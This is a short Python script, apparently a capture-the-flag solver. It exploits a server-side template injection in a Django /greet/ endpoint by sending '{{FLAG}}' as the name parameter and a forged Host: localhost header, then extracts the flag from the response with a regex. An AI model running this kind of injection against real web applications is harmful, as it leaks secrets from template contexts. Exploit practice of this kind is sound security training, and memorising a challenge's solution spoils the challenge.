import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# Django SSTI: name is concatenated into the template source; the flag sits in the context
# ALLOWED_HOSTS only accepts localhost/0.0.0.0, so send Host: localhost
req = urllib.request.Request(base + '/greet/?name=' + urllib.parse.quote('{{FLAG}}'), headers={'Host': 'localhost'})
body = urllib.request.urlopen(req).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit(1)
print(m.group(0))
